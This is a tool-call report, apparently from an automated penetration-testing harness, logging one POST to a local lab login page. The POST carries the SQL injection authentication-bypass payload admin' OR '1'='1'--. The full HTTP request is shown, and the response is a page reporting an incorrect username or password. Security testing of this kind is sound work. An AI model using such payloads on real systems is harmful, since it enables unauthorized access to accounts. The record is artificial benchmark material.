# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: sqli_auth_bypass_admin_or
- **Call ID**: 3JX1ji77vSDe0aTI1ZOi7w4giHQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' OR '1'='1'--&password=anything
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32780/login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32780/login.php)
[info] request packet (307 bytes):
POST /login.php HTTP/1.1
Host: 127.0.0.1:32780
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 58

username=admin%27+OR+%271%27%3D%271%27--&password=anything
[info] remote 127.0.0.1:32780 is open
[info] dns: 249ns, connect: 178.854µs, server: 932.121µs, total: 1.50744ms
[info] response: HTTP/1.1 200 OK (body size: 1135)
[info] response packet [size:1313] saved to /home/djx/yakit-projects/temp/http-response-2280156493.txt
[info] response packet (1313 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Fri, 04 Dec 2026 04:38:55 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1123

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Login</h1>
                <form action="login.php" method="post">
            <label for="username">Username:</label>
            <input type="text" id="username" name="username" required>
            
            <label for="password">Password:</label>
            <input type="password" id="password" name="password" required>
            
            <input type="submit" value="Login">
        </form>
        <p>Incorrect username/password</p>    </div>
</body>
</html>


``````````

## STDERR

(empty)
